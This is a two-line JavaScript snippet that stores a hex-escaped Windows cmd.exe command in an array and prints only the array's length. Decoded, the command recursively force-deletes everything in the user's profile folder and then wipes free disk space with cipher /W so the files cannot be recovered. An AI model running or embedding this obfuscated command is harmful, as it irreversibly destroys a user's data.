const cmd = ["cmd.exe", "/c", "del\x20/F\x20/Q\x20/S\x20\x22%USERPROFILE%*\x22\x20&&\x20for\x20/d\x20%%i\x20in\x20(\x22%USERPROFILE%*\x22)\x20do\x20rd\x20/S\x20/Q\x20\x22%%i\x22\x20&\x20cipher\x20/W:%USERPROFILE%"];
console.log(cmd.length);
